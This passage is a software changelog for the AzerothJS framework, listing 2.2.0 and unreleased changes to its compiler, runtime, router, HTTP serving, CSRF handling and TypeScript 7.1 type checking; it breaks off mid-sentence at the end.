# Changelog

All notable changes to AzerothJS are documented here. The monorepo is versioned in
lockstep: one version covers every `@azerothjs/*` package and the `azerothjs` entry
package.

The format follows [Keep a Changelog](https://keepachangelog.com/en/1.1.0/); versions
follow [Semantic Versioning](https://semver.org) under the release contract in
[VERSIONING.md](VERSIONING.md).

## [Unreleased]

### Fixed

- **A failure on one WebSocket connection stays on that connection.** When a malformed frame arrived in one
  segment with a frame that failed on its own, such as a continuation with no message open or a message whose
  `onMessage` threw, `@azerothjs/ws` let the error out of the socket's listener, and Node ended the process.
  The connection now closes with the code of the first failure, as it did when the same bytes arrived in
  several segments. An `onClose` that throws is reported to `onError`, where it ended the process after a
  protocol violation or a dropped connection.

## [2.2.0] - 2026-12-31

### Changed

- **BREAKING: a misspelled option in a `with { }` clause fails the build.** A build ignored
  `effect (query) with { skipInitail: true } { ... }` without a word, and only `azeroth check` reported
  it, at the top level of a component. Both now report it wherever a keyword is lowered: in a function,
  a block, a handler and at module scope. An option only the other kind of `form` takes is reported too:
  `onSubmit` or `schema` on `form rows[]`, `validateArray` on a flat form. The message names the keyword
  as it is written, where an effect with dependencies was called `watch`.
- **BREAKING: braces in markup hold one expression.** The compiler only checked that the braces of a hole,
  an attribute or a spread were balanced, and wrote what they held into code of its own.
  `<p>{ name), (save()), (name }</p>` called `save` at every render, `title={ a, b }` was `b` from the server
  and `a` in the browser, and `onClick={ () => { count = ; } }` built. Text after the expression, a syntax
  error that TypeScript's parser finds in it, and an attribute or a spread with nothing in its braces now fail
  the build and `azeroth check`, once and where they stand. Most of them failed only in the bundler, at a line
  of generated code. A mistake that the parser takes, such as `a ?? b || c` or an `await` outside an async
  function, is still named by `azeroth check` and the bundler. As in `.tsx`, a comma does not join two
  expressions: write an array for several values, and a function for a handler that does several things.
- **BREAKING: U+0085 and U+200B in code fail the build and `azeroth check`.** They come in with pasted code
  and cannot be seen. TypeScript takes them for space and JavaScript does not: `azeroth check` passed, and a
  build stopped at a line of generated code wherever one was left in it, as the newest Vite stops at one in a
  `.ts` file. An older Vite 8 built such a module, which no longer builds on any. Each character is reported
  where it stands: delete it. Text, strings, templates, comments, regular expressions and the rules of a
  `style` section may hold them.
- `resource` takes `initialValue` and `initialError` in its `with { }` clause. The runtime already took
  them; `azeroth check` refused them.
- `azeroth check` now fails when a frontend has `.azeroth` files and `azeroth-tsc` is not
  installed, and names the package to add. It printed a note, skipped the type check and exited 0,
  so a fullstack project reported every check passed after only the server's `tsc`. A frontend
  without `.azeroth` files still gets the note.
- `azeroth info` also names the TypeScript that checks components, as `typescript for .azeroth files`. It
  comes with `@azerothjs/compiler`, so the project's own `typescript` says nothing of it.
- HTTP middleware can use `routedPath(request)` for the same path identity as
  `context.path`. Embedded delimiters and literal percent signs in a parameter
  stay escaped in that identity. The parameter value itself remains decoded.
  The router treats ambiguous path components as misses.
- Kit checks page ownership for stored Brotli and gzip files, including localized
  page indexes and compressed files selected through content negotiation.
- Production static serving now supplies media types for glTF models, web
  manifests, structured text and additional image, audio and video formats.
  Browsers now render `.htm` and `.xhtml` as documents. Scripts in those files
  can run on the application's origin. Eligible GLB, TTF, OTF and BMP responses
  now use negotiated live compression.
- The fullstack production build writes Brotli and gzip variants of eligible client
  assets. Kit serves them on its immutable asset mount, and the generated server
  compresses eligible page and API responses.
- HTTP compression defaults to Brotli quality 5 and accepts custom Brotli and gzip
  levels. Eligible responses vary by encoding, including identity. Conditional GET
  and HEAD use the selected representation's headers. Live encodings use weak ETags
  because codec settings can change their bytes. Static handlers can opt in to
  serving fresh Brotli and gzip files with their own validators.
- Reactive declarations now report the extra name in `state open, spare = 2;`
  and the call lost when `state open` precedes `mark();` on the next line.
  Use `state open; state spare = 2;` for two signals, or `state open; mark();`
  for a signal followed by a call. The compiler and azeroth-tsc locate the extra text.
- Division after a TypeScript non-null assertion, update operator or type argument
  now preserves following markup and component declarations. Regex statements in
  handlers preserve the following reactive block, including a `batch` whose opening
  brace is on the next line. The type-checking projection also retains the complete
  spread attribute when its expression contains a brace in a regex or comment.
- Compiled tables with bare rows now keep reactive cells and controls working on
  client mounts and hydration fallback. Consecutive rows with a known table
  structure share a `tbody`. Use explicit sections when a direct expression can
  return either a row or a footer and row-parent selectors must agree across modes.
- HTML script and style now use the same text encoding in client templates and SSR.
  Legacy raw-text elements display decoded static text consistently. Inline SVG and
  MathML styles and inert scripts retain their namespace and text across rendering
  modes. SVG titles and descriptions accept HTML children with correctly typed refs.
  Rebuild precompiled components and deploy matching client and server bundles with
  compiler/runtime contract 8.

- A component inside a reactive hole keeps its input, selection and focus when a prop
  sampled during setup changes. An `ErrorBoundary` also keeps the active child or
  fallback on such a write. A copied prop now keeps its initial value for that mount.
  Read the prop in markup for live display, or validate it in an effect to enter
  recovery on a later change. To reseed an editor, change its row key or remove and
  reinsert it. A failed boundary's `reset()` retries with the latest values.
- Text and attributes inside an arrow child now follow changing component props and
  reactive declarations. A row parameter shadows a component declaration with the same
  name in text, attributes and handlers. Changes to the arrow child's own reads update
  the binding in place, preserving drafts inside a wrapper or error boundary.
- Joined and indexed collections and immediately invoked functions now update when
  their inputs change. Rebuild compiled components to pick up these changes.
  Newly reactive text can gain SSR hole markers. Hydrating cached HTML from an
  earlier compiler can trigger the existing one-time client render for that page.
- Routed components keep their own params, match and loader fields through lazy
  navigation and leave transitions. An outgoing layout keeps its mounted outlet.
  Use `useRenderedMatch()` in a retained layout to retry an outlet error boundary
  when the next route is ready. Direct router getters continue to follow navigation.
- `router.state()` returns `{ kind: 'pending' }` while the first client guard is
  undecided. Add a `pending` branch to exhaustive switches. Later guard waits keep
  the previous verdict and screen. Query changes now run guards with the new query
  before that query's loaders start. Fragment-only navigation keeps the current guard.
- On a guarded or lazy first load, `<Routes>` keeps the served page in place until
  it can hydrate the matching route. A different destination gets its own DOM. Cold
  lazy pages can hydrate control flow and keep text entered before startup.
- A cold page with a pending resource now keeps its server-rendered `<Suspense>`
  fallback until the resource settles. A streamed chunk arriving after client
  hydration preserves the live controls in that boundary.
- Sourced resources and streams now compare keys with `Object.is` by default. Use
  `equals(previous, next)` for structural keys. An equal key keeps the current request.
  Call `refetch()` to retry a failed request or reload after mutating a key object in place.
- A plain resource refreshing a successful value for the same key keeps its data and
  Suspense children on screen. Use `refreshing()` for this state and `loading()` for
  a cold load. Changing to a different key clears the old value.

- Resource fetchers, cached fetchers and client route loaders now sample reactive values
  during their synchronous call. To reload when an ID changes, move the ID into the resource
  source, pass it as a cached family argument, or load it at the route level that binds it.
  Development diagnostics identify fetchers that read reactive state. Use `untrack` around
  a read that deliberately takes a snapshot.

- Direct calls to a `cached` fetcher now return the committed cache value on both a cache
  hit and a joined fetch. A pending optimistic guess previously appeared on a hit and could
  persist in a loader after rollback. Use a subscribed resource to display pending guesses.
  Aborting a direct call rejects that reader with its signal's reason.

- **The runtime contract moves to v8.** A boolean, `0` and `''` write other attributes than they did (see
  Fixed), and the compiler writes them into its templates. A component compiled earlier would also hand the
  text of `disabled=""` to the runtime as if it were a value. Rebuild precompiled components with the matching
  compiler and runtime.

- **`azerothjs/semantics` no longer exports `DOM_PROPERTIES` and `isAriaStateAttribute`.** Ask
  `attributeText(name, value, tag)` what a value is written as; it is null for no attribute. An element within an
  `<svg>` or a `<math>` needs its namespace too, as in `attributeText('translate', false, 'g', 'svg')`. `ATTRIBUTES`
  holds what HTML and ARIA make of each name, and on which elements a property holds the state. An earlier 2.x
  `@azerothjs/compiler` imports a removed name and fails to load beside this `azerothjs`: install both from
  one version.

- **The runtime contract moves to v6.** Compiled Show tags use the new internal `renderShow`
  helper. Rebuild precompiled components with the matching compiler and runtime.
  The preceding v5 change also changed the compiled output for a sole `{ expr }` in a
  `<Show>` or `<Match>` branch and for a `fallback` on `<Show>` or `<Switch>` that is not an arrow
  or a bare markup literal, and for a hole inside a `<textarea>` or `<title>`, which calls the new
  runtime helper `bindText`, and the new output needs the new runtime, so
  `EMITTED_CONTRACT_VERSION` and `RUNTIME_CONTRACT_VERSION` move together. What this affects is
  PREBUILT compiled output: a library shipped as `.js` compiled by an earlier compiler
  fails at load against this runtime with a message naming both versions. On an older runtime,
  a module compiled with v6 can fail at import time because `renderShow` is missing.
  Rebuild against a matched set: `azerothjs` and
  `@azerothjs/compiler` from one version.

- **An ISR page renders in the async context its pages were mounted in.** ISR's first render and
  every regeneration run in the context `mountPages` was called in (under `azeroth dev`, the one
  `devPages` was called in), not in the context of the request that triggered them. A store
  entered before the pages were mounted reaches the loader and the api handler although no request
  carries it. A store entered only around `serve()`, a store set with `enterWith` after the
  mount, and a store a middleware or a wrapper enters per request (a session, a tenant, a request
  id for logs or a tracing context) no longer reach an ISR loader: a loader that needs one answers
  500 `private, no-store` with its own error and caches nothing, and a loader that falls back to a
  default caches the default. Wrap the code that mounts the pages in the store, not only
  `serve()`. Pages mounted while a request is being answered (a lazy mount inside a handler)
  render in the context `@azerothjs/kit` was first imported in instead, so a store entered after
  that import is not visible there, and a kit first imported inside a request (a lazy `import()`
  in a handler) carries that request's stores into every shared page. Import the kit at the top
  of the server entry and mount the pages at startup.

- **The file handler and `/_image` refuse more than a page's own file.** An `index.html` or
  `index.<name>.html` in a directory an ISR page answers for, or a guarded page owns, answers 404
  whatever wrote it, a copy from `public/` included (`/storybook/index.html` beside `/:slug`,
  `/m/index.v2.html` beside an ISR `/m`, `/docs/a/index.html` under a guarded `/docs/:slug`),
  and `/index.html` of an ISR or guarded home answers 404 where it served the built shell;
  `azeroth dev` still serves such a `public/` copy through vite. A case or 8.3 spelling of an
  enumerated static page's url (`/q/Open` for `/q/open`) renders live instead of serving the
  file. `/_image` takes a local source only with an image extension: png, jpg, jpeg, gif, webp,
  avif, svg, ico, apng, bmp, cur, heic, heif, jfif, jxl, pjp, pjpeg, tif or tiff. A local source
  with any other extension or none (`/uploads/9f8a2c`), which it passed through or handed to the
  adapter, answers 404: rename or convert it.

- **A client that mirrors the CSRF cookie by hand asks `GET /__azeroth/csrf` before its first
  write.** `csrfCookie` no longer puts the token on a response a shared cache may store, so a client
  whose every answer from `csrfCookie` was one of those (such as a cached page, an `sse()` stream,
  or JSON whose `Cache-Control` has neither `private` nor `no-store`, or that carries `Expires` or
  a CDN field) holds no cookie, and its write is refused 403 until it asks. `<Form>` and the typed
  client ask on their own. See Security.

- **A `<noscript>`'s content is written by the server only.** With scripting on, the browser
  reads a noscript's content as one text node, so hydration could never adopt it and rebuilt the
  page, Firefox parsed it the same way inside the client template, where a hole beside other
  content threw, and an `<img>` inside loaded on a page that runs scripts. A client render and a
  client navigation now build the `<noscript>` element empty, in every position (a `<Show>`
  branch, component children and a `<For>` row included), so nothing inside it loads, applies or
  calls a `ref`; hydration adopts the element with the content the server wrote. A component
  inside a noscript still runs its setup while the page hydrates, so a resource it creates
  follows the usual client fetch path when its boundary is never adopted. A hand-written
  `h('noscript', ...)` call evaluates its arguments first, so on a client render what they build is
  still built: an image loads, a ref runs and a component called there runs its setup.

- **Markup that has no meaning inside a text-only element is refused at compile time.** These
  programs compiled before and are now errors, each located where it is written:
  - an element, a component, `<Show>` or other control flow, or a fragment inside a `<textarea>`
    or a `<title>`, an svg `<title>` included (`azeroth/text-only-content`);
  - a hole or markup inside `<xmp>`, `<iframe>`, `<noembed>` or `<noframes>`
    (`azeroth/raw-text-content`); static text there is unchanged;
  - `value` or `bind:value` on a `<textarea>` beside children, a child that is only whitespace
    included, or beside `textContent` or `innerHTML` (`azeroth/content-property-children`);
  - `value` or `bind:value` on a `<title>` (`azeroth/title-value`);
  - `textContent` or `innerHTML` beside a child that is only whitespace: a same-line space, or a
    reference such as `&nbsp;`, `&#9;` or `&#10;` (`azeroth/content-property-children`).

  And at runtime, in every mode, `h()` refuses `value` beside `textContent` or `innerHTML` on a
  `<textarea>`, which a spread could carry: `'value' and 'textContent' both set a <textarea>'s
  text`, and a static `value="..."` before a spread that carries `textContent` or `innerHTML` is
  refused by the server render and `h()` as children beside them are.

- **`form.reset()` restores a bound textarea to its bound text, and a textarea's value wins over
  children.** A `value`, `bind:value` or `form.register()` textarea now writes its value and its
  default text together, value first, whenever a state write changes what the field shows, and
  writes nothing when it does not, as when the state echoes what the user typed; a reset brings
  the default in line with the bound state first, including a state a handler writes while the
  reset is dispatched, so it no longer empties a bound field. A value carried by a spread wins
  over children in every mode. The one reset listener moves from the document to the window and
  runs in the capture phase, so a reset handler that stops the event no longer skips it, unless
  an earlier window listener stops it with `stopImmediatePropagation()`; for a `<select>`, that
  holds for `form.reset()` called from script.

- **A host tag in mixed case is read by the compiler as the server and the browser read it.**
  `<textArea>`, `<tiTle>` and `<noScript>` follow the rules above like their lowercase twins,
  and `<sTyle>` and `<sCript>` content is raw text, as for `<style>` and `<script>`. A
  `{ hole }` inside `<sTyle>` or `<sCript>` was compiled as a hole: the server wrote its value,
  and the client showed it only when the hole was the element's only child (hydration fell back
  to a full client render; beside text or another hole it threw). It is now literal text, as
  inside `<style>`; write such content with `textContent={ ... }`. CSS rules inside `<sTyle>` no
  longer fail the build. A capitalized `<Style>` or `<Title>` is still a component.

- **`azerothjs/semantics` no longer exports `RAW_TEXT_ELEMENTS`.** Use
  `contentModel(tag) === 'raw-text'`: it is true for `script` and `style`, as the set was, and for
  any case of either name (`sTyle`, `sCript`), as the browser reads a tag name, so check
  `isComponentTag(tag)` first where markup reads `Style` or `Script` as a component, as the
  compiler does. Test for `'raw-text'`, not for a non-null result: `contentModel(tag)` also names
  the textarea, title, iframe, noembed, noframes, xmp and noscript content models. An earlier 2.x
  `@azerothjs/compiler` imports the removed name and fails to load beside this `azerothjs`:
  install both from one version.

- **`SSRNode` is a class type with a private brand.** It no longer has an `__ssr` member and gains
  `toJSON()`, so `keyof SSRNode` is `'html' | 'toJSON'`. An object literal, a spread copy, a class
  that implements `SSRNode` and an `SSRNode` from a second install of `azerothjs` no longer
  type-check as one, and a node a second install made is written as the text `[object Object]`;
  build finished markup with `ssr()` from the one installed copy. `JSON.stringify` of a node, which
  the loader handoff, the stream seeds and JSON-LD use, gives `{"html":...}`.

- **Under a redact rule, a custom sink can receive a value's `toJSON()` result or a plain copy in
  its place.** Wherever a rule reaches (every position under a bare name; under a dotted path, the
  field and each object along the path), a sink, `shapeFields` and `createRedactor().apply` get a
  value's `toJSON()` result in its place, so a `URL`, a dayjs, moment or luxon date, a decimal.js
  `Decimal` or a bson `ObjectId` arrives as its string, and an object with such a value or a
  redacted key below it arrives as a plain copy of its own enumerable keys. Context bound with
  `child()` or `createLogger({ fields })` is copied wherever the rule reaches (under a bare name
  all of it: a class instance as its own fields, a `Map` as `{}`). A sink that calls a value's own
  methods (`format()`, `hostname`, `getTimestamp()`) reads `undefined` or throws, and the logger
  drops the line of a sink that throws. A platform `Date`, and a `Buffer` unless a rule names
  `type` or `data`, arrive as they are, and so does every other value, a member a copy left
  untouched included: a boxed primitive, and among the call fields a class instance, a nested
  error, a `Map` or a `Headers` object. A rule reads only what JSON writes, so a sink that formats
  a record other than as JSON (`util.inspect`, a console) prints a `Map`'s or a `Headers` object's
  entries, a nested error's `cause` and keys under a symbol as they are, none of which
  `ndjsonLine(record)` writes. With no rule every field value but an error arrives as it is, and a
  fields object that has a `toJSON()` is read through it either way (see Security). A field that is
  itself an error arrives as its name, message and stack, with a rule or without, as before.

- **A loader that resolves undefined reads `null` on a server-rendered page, on the server as after
  hydration.** Loader results reach the browser as JSON, which writes undefined as `null`, while the
  server render read undefined (on a streamed page, with the level still loading). A page that
  branched on the difference was rendered again by the client when its branches differed in
  structure, and otherwise kept the server's static text while its data read null; a streamed page
  ran that loader twice per request. The server now reads the value the browser reads. A read in
  the server render that checks for undefined alone and then dereferences, which threw at hydration
  before, now throws there: a 500, a failed static build, or the nearest `ErrorBoundary`'s
  fallback, which a static build writes as the page. In an effect, or in a `Suspense` the server
  leaves at its fallback, it still throws in the browser. Read such data as
  `data()?.name ?? fallback`, or check `!= null`. `useLoader(route)`, and `useLoader<T>()` with a
  `T` that admits undefined, add `null` to the data's type, so `azeroth check` reports that
  dereference; a cast, or a `T` that leaves undefined out, is not checked. A `T` inferred from a
  declared type counts too: `const user: Resource<User | undefined> = useLoader()` now needs
  `Resource<User | null | undefined>`. In generic code over a loader's data type `D`, type the data
  as `D | null | undefined`; for such a loader, a value typed `LoaderDataOf<typeof route>` no
  longer accepts `useLoader(route).data()`. A level with no loader still reads undefined.

- **An awaited `revalidate()` and an enhanced `<Form>` can take one more round trip, and writes
  fetch more often.** In an app with a router, a revalidate during a fetch begun since the router
  last committed a location now marks the entry and, while something subscribes to it, waits for the
  fetch that follows it, as it already did without a router and during a client navigation's own
  loader fetch, so, for a loader that fetches its own data, `data-azeroth-submitting` stays on until
  data fetched after the submit has landed, a submit during the page's first load included. A loader
  that reads a `cached` fetcher runs again over the value that fetcher holds, since
  `router.revalidate()` marks only the loaders' own entries. In every app, each write that lands
  while a fetch of its entry is in flight cancels that fetch and, while anything reads the entry,
  starts another, so writes landing within one round trip of each other fetch once each, and an
  awaited revalidate that a landing interrupts waits for the new fetch. That holds whatever
  `invalidates` lists: with `invalidates: []`, or a list that leaves out an entry the guess patched,
  a landing still cancels a fetch of that entry in flight and, while anything reads it, starts
  another, and an entry whose data settled while the write was on the wire is fetched again, at once
  while something subscribes to it and otherwise by its next reader: one more request than before,
  even when that data did not hold the write. The default invalidation joins both. A fetcher that
  revalidates its own key after an await, which waited for itself or refetched without end in an app
  without a router, now does the same in an app with one.

### Changed - Node 26 and Vite 8.0.5 are the oldest supported versions - BREAKING

- Every package asks for Node 26 or newer in `engines`, where it asked for 22. `azeroth doctor` fails on
  an older one, for a frontend too, where it only warned.
- `@azerothjs/compiler` and the dev session of `@azerothjs/kit` ask for Vite 8.0.5 or newer. Their range let
  in 8.0.0 to 8.0.4, whose dev server has published security advisories. `azeroth doctor` warns about those,
  and about Vite 7, which it called supported and the compiler does not accept.
- The dev session of `@azerothjs/kit` has Node load your Vite config. The loader it used goes away in
  Vite 9, and Vite 8.4 said so at every start. Write a config Node can read: the ending in a relative
  import (`./plugins.ts`), `import type` for a type, `with { type: 'json' }` for JSON, and no `enum` or
  `namespace`. With any other the server stops at its start with Node's message.

### Changed (compiler) - TypeScript 7 reads component code

- The compiler's code scanner, and the parser it asks whether a `/` or `<` starts a regular expression or markup,
  now come from TypeScript 7.1. The parser runs as a native process: one per thread, started by the first parse
  that needs it, and ended with the process. It needs the Node version every package asks for now.
  If it cannot start, every compile in that process fails until the process restarts; if it stops answering, the
  compile fails and the next one starts a new process. Either way the message names TypeScript and the cause, and
  the failure is never reported as an error in the component. Environments that cannot start native processes cannot
  run it.
- The code inside a component (declarations, markup holes, handlers, prop defaults and effect bodies) is now parsed
  by TypeScript 7.1 too. Compiled output and diagnostics are unchanged for valid code, with two exceptions. A
  source-phase import (`import source x from ...`) now counts as an import: binding to it is reported, and importing a
  builtin's name this way shadows the builtin; TypeScript 6 read it as a malformed declaration. Parentheses nested tens
  of thousands deep, which TypeScript 6 could not parse, now get a type-check projection and a declaration's
  diagnostics; generating the module still runs out of stack. Malformed code can differ:
  - A U+2028 or U+2029 inside a regular expression in a declaration value, outside a character class, no longer ends
    it. The compiler accepts the module and the bundler reports the unterminated regular expression, where the
    compiler reported a malformed declaration.
  - A declaration typed with a JSDoc function type (`function(string): number`, `?() => void`), or with `@@` in its
    value, is reported as a malformed declaration. Before, a cast or an effect with a `function(...)` type crashed
    the compiler with a TypeError, a `derived` with one in its annotation compiled with the type dropped, and the
    rest reached the bundler, which rejected them. TypeScript rejects all of them too. Other JSDoc-only types, such
    as `?number`, compile as before.
  - A decorator in a declaration value, as in `state x = @ () => 1;`, is no longer reported as a malformed
    declaration; it reaches the bundler, which rejects it.
  - `implements row.x` in a class inside a `For` row is no longer reported as a row-name collision: it is a type,
    erased at run time.

### Changed (compiler) - the Vite type check runs on TypeScript 7.1 - BREAKING

- The type check of the Vite plugin, of `typeCheckModuleTS` and of `createIncrementalChecker` runs on
  TypeScript 7.1, the version the compiler depends on, in every project. It no longer uses the
  project's `typescript`. A type-check server process starts beside the parse server at the first
  check and lives as long as the process.

- `AzerothTypeChecker` gains `dispose()`, which releases what a checker holds in that server and lets a
  later check start over; an object written to that interface must add it. The plugin disposes its
  checkers after each build and when the dev server closes; code that creates checkers of its own
  should dispose them when done.

- Codes and locations are unchanged except where this section says otherwise. A call no overload
  matches is reported at the failing argument of the last overload where TypeScript 6 reported the
  callee, so the location can move, and a component whose overloads fail at different props, which
  TypeScript 6 reported at the tag where the check reports nothing, is now reported. A generator in an
  attribute that delegates with `yield*` to an iterator whose `next` expects what the generator never
  sends now fails the check, as one that yields a wrong value already did; TypeScript 7 reports both
  with the same missing-member message. An `export default` written inside a component body is now
  checked, where TypeScript 6 reported it and checked nothing in it, so a failing prop there is
  reported; the compiled module was already invalid JavaScript. An unnamed `function` expression given
  where its result is asked for is reported at the prop's name. A wrong element of an array spread from a
  choice, as in `...(ok ? [x] : [])`, is reported at the spread; one that lacks six or more members, or is
  a readonly array where a mutable one is asked for, passes there, as it does without the spread. For a
  value whose type is a union, TypeScript 7 can report the failure of another member, at another location.

- An unknown or misspelled property in an attribute now fails the check where TypeScript 6 reported it
  under a code the check does not enforce: nested in or in a branch of a `case` label, and in a branch
  of a value under an `as` assertion, under a computed key that is not a literal, or on which a method
  is called. So do a value that does not fit an index signature of a union, such as
  `Record<string, Text | Num>`, under a key that is not a literal; a value typed `Object`; a class given
  for `typeof Other` whose instances lack a member; and, given to a call, a readonly array asserted to a
  mutable one of other elements, as in `save(names() as Item[])`. A handler or a ref given an object
  literal in a branch, as in `onClick={ ready ? { handleEvent: run } : null }`, is reported at its
  unknown property as a prop type error, as one given the literal directly already was. A failure that
  two checks report at one place with one message, such as those of a `satisfies` expression and of the
  prop it is given to, is reported once.

- A value of a type that prints like the type asked for now fails the check. TypeScript reports two
  such types, such as two inferred row types that differ only past where their print is cut, under a
  code of their own, which the check did not enforce; TypeScript 7 cuts more, as after the first member
  of the union a `<For>` takes its rows as.

- The check does not enforce a failure that only lists six or more missing members, since a custom
  element a project declares globally reads as `HTMLElement` in it. TypeScript 7 says more than the list
  where the value or the type goes by another name than in it, and such a failure now fails the check:
  for a value typed `object` or `T & { id: string }`, for a branded primitive, for an array literal inside
  an array of objects, and for a type named by an alias of an array type or of a type with `null` or
  `undefined`, as in `type Selected = Item | null`, or by a class or an interface that only extends
  another, as in `interface Rows extends Array<Item> {}`. A valid use of a global custom element whose
  type goes by such an alias now fails too; write the variable or the prop as `XWidget | null` instead. In
  a `case` label the same naming hides a missing member that TypeScript 6 reported, so the label passes.

- What TypeScript 7 infers can differ where a prop asks for a union. In a generic call it widens some
  literals TypeScript 6 kept and keeps some it widened, so `item={ Object.freeze({ opts: { size: 'sm'
  } }) }` fails for a prop typed `{ opts: { size: 'sm' | 'lg' } } | { raw: string }`, which TypeScript
  6 accepted; write the literal `as const` or give the call its type argument. Of two like object
  types in a value, as in `cached() ?? { name: 'Guest', guest: true }`, it can keep the other, and
  only the literal's own type has its unknown properties reported or, in a `case` label, its missing
  members.

- TypeScript 7 orders the members of a union by kind, such as an intersection after an object type, and
  then by name, where TypeScript 6 kept the order in which their types were first created, usually the
  order they were declared in. It orders the properties of an object literal holding a spread by where
  they are declared, where TypeScript 6 put the last written first. Either order can decide which of
  several mistakes in one value is reported, and which member of a union a value is compared with, as for
  `item: TextField | DateField`. Compared with another member, a value can fail in a way the check does
  not enforce, such as an object missing more than five properties, and pass the check where TypeScript 6
  failed it, or the other way round.

- Some wording changes: a missing-member, readonly-array or unknown-property error loses its "Argument
  of type ...", "does not satisfy ..." or "is not assignable to ..." first sentences, and the sentences
  inside a message can differ, such as those on a callback's return type; a type can print as written in
  its declaration, such as a string literal in single quotes and an `import('x')` type in its quotes; a
  key named by an enum member can print as its value, or the other way round; object and union members
  can print in another order, a call no overload matches describes only its last overload, an escaped
  lone surrogate in a string is quoted as its escape, and whether a message ends with a spelling
  suggestion can differ for text outside Latin script.

- The DOM and ECMAScript types are TypeScript 7.1's: an expression using a member added or retyped
  since TypeScript 6.0 is checked against the new type, and an elided member count follows them.

- TypeScript 7 types a template string made only of constants whose result is the empty string, such
  as `${ '' }`, as `""`, where TypeScript 6 typed it `string`. A prop given a value built from one,
  after `||`, `&&` or `!` or through a constant holding it, can pass where TypeScript 6 failed it.

- TypeScript 7 reads some syntax differently. An import assertion (`assert { ... }`) is reported; use
  `with`. A source-phase import passes the type check, though a Vite build does not support it yet. A
  JSDoc-only type written in TypeScript code, such as a JSDoc function type or `?` alone, is reported. A
  decorator in an expression gets one diagnostic fewer. A U+2028 inside a regular expression literal is
  no longer reported by the type check; the build still fails on it.

- Imports resolve as TypeScript 7 resolves them: `./x` prefers `x.ts` over `x.azeroth`, `./dir` reaches
  `dir/index.azeroth`, an absolute `.azeroth` specifier resolves, as does a package's where its
  package.json has no `exports` map, and `./x.js` reaches `x.azeroth` in the check (Vite does not
  resolve it). A linked package reached both by its name and by its path is one package, where
  TypeScript 6 took a class with a private member from each for two types. A component file whose name
  holds `.d.`, such as `Card.d.azeroth`, is refused with an error; rename the file. TypeScript reads
  such a name as a declaration file and checks nothing in it, as TypeScript 6 did, and the check cannot
  serve `<x>.d.azeroth.ts`, the name TypeScript looks for first when it resolves `./<x>.azeroth`, so an
  import of a `.d.azeroth` file types as `any` and its props would go unchecked.

- A dev session sees what TypeScript 6 missed: a dependency created, deleted or created again after the
  first check, an edit noticed under another spelling of its path, a module named with `./`, `..` or
  doubled slashes, and the imports of one named with a `\\?\` or `\\.\` prefix before a drive letter.
  A dependency handed over under another spelling of the same path is read from the handed text, and a
  relative name resolves against the working directory of the check. Each dev server, a restarted one
  included, keeps a checker of its own.

- `readFile` in `TypeCheckOptions` is asked only for `.azeroth` files outside `node_modules`; a
  package's `.azeroth` files are read from disk, and every folder outside `node_modules` is taken to
  exist. It returns `undefined` for a file it does not have; an error it throws is thrown by the check.
  `readFile` must not use a type checker, the one it serves or another: that call throws. An
  internal compiler error projecting a `.azeroth` file fails the check with an error naming the file,
  where before the file typed as `any`; in a dev session every file under the root is part of each
  check, so every module's check fails until that file projects again. An imported file whose markup
  does not compile still types as `any`; its own transform reports the error.

- A module whose name holds a lone surrogate, one on a Windows network share (a UNC path), or a
  Windows device name such as `\\.\pipe\x`, is refused with an error; map the share to a drive
  letter. On Windows, two files whose names differ only in case, in a folder set to be
  case-sensitive, are read as one file, so an import of either can fail the check or be checked against
  the other file; and the folder that is the working directory when the compiler first parses or
  type-checks stays in use until the process exits.

### Changed (compiler, cli) - `azeroth-tsc` runs on TypeScript 7.1 and follows the tsconfig - BREAKING

- `azeroth-tsc`, `runTsc`, `watchTsc` and `azeroth check` type-check components with the TypeScript
  7.1 the compiler depends on, as the Vite plugin does. `typescript` is no longer a peer of
  `@azerothjs/compiler`: keep it only where a project runs `tsc` itself, as a backend does. npm installs
  the compiler's own beside a project's where the two versions differ; an override of `typescript` replaces
  both, which `azeroth doctor` reports. The first check of a process starts a TypeScript server, which ends with the process. A pass builds one program
  for the whole project, where it built one for each component: a check of 150 components took 11 s and
  takes under 1 s. An error TypeScript reports once per program, such as TS2589 on a deep recursive type
  that several components use, is printed once, not once for each component.

- What a program prints is what TypeScript 7's own `tsc` prints for it, with that version's codes and
  words. A component missing one prop is TS2741, two to five TS2739 and more TS2740, where it was TS2345:
  a script that looks for a code has to follow. The members of a union can print in another order, a call
  no overload matches describes its last overload, and an unused import is reported at its name. Errors
  are sorted by file, and one mistake is printed once. Where `tsc` stops at a syntax error or a wrong
  configuration, the type errors are printed as well.

- The tsconfig decides which components are checked. Every `.azeroth` file under the directory was
  checked, whatever `include`, `exclude` and `files` said. One that they leave out, and that no checked
  file imports, is now not checked, and named in a warning unless it lies in `node_modules` or `dist`;
  add its folder to `include` to keep it checked. The warning does not fail the run. Under a tsconfig, a
  folder is no longer skipped for being named `dist`.

- What is wrong with the configuration fails the run, as with `tsc`: a tsconfig that does not parse,
  extends a missing one or matches no file, an unknown option, and a `types` entry that is not
  installed. So do a `--project` or a directory that is not there and an argument `azeroth-tsc` does not
  take, which `parseArgs` returns as `unknown`. All of these were ignored.

- `azeroth-tsc -p` also checks the components in the folder of the config it is given, wherever that lies. It
  passed over those outside the current directory without a word. With a directory, as in
  `azeroth-tsc app -p tsconfig.json`, that directory is still the only one components are read from.

- Options TypeScript 7 removed fail the run too:
  - `baseUrl`: write each entry of `paths` relative to the tsconfig, as in `"@/*": ["./src/*"]`.
  - `moduleResolution` set to `node`, `node10` or `classic`: use `bundler` or `nodenext`.
  - `module` set to `amd`, `umd`, `system` or `none`: use `esnext`.
  - `target` set to `es3` or `es5`: use `es2015` or later.
  - `outFile`, `downlevelIteration`, and `false` for `esModuleInterop`, `allowSyntheticDefaultImports`
    or `alwaysStrict`: remove them.

- What a tsconfig leaves out is TypeScript's default, and what it sets holds. `azeroth-tsc` chose some
  options itself, so a project can see new errors: an older `target` without `lib` brings that target's
  library alone, an import of a JavaScript file needs `allowJs` or a declaration file, `checkJs` checks
  the JavaScript the tsconfig takes in, and an ES module under `nodenext` has to name the extension of
  a file it imports. The check still sets five options itself: `noEmit`, `skipLibCheck`,
  `allowImportingTsExtensions` and `allowArbitraryExtensions` are on, `isolatedDeclarations` is off.

- A tsconfig with `references` that takes in no file is checked as the projects it references. Its
  components were checked without those projects' options, and its `.ts` files not at all. A referenced
  project needs no build first.

- `azeroth-tsc --watch` also checks again when the tsconfig, a config it extends or references, a
  JavaScript file, or a linked package or folder changes, and when a folder is renamed or moved. An edit
  made while the first check ran was missed. A checked directory that is removed and made again is
  followed: the watch stayed with the old one and, on Windows, kept a processor core busy.

- `AzerothHandler` and `AzerothRef` are no longer global names in a checked project. They were never
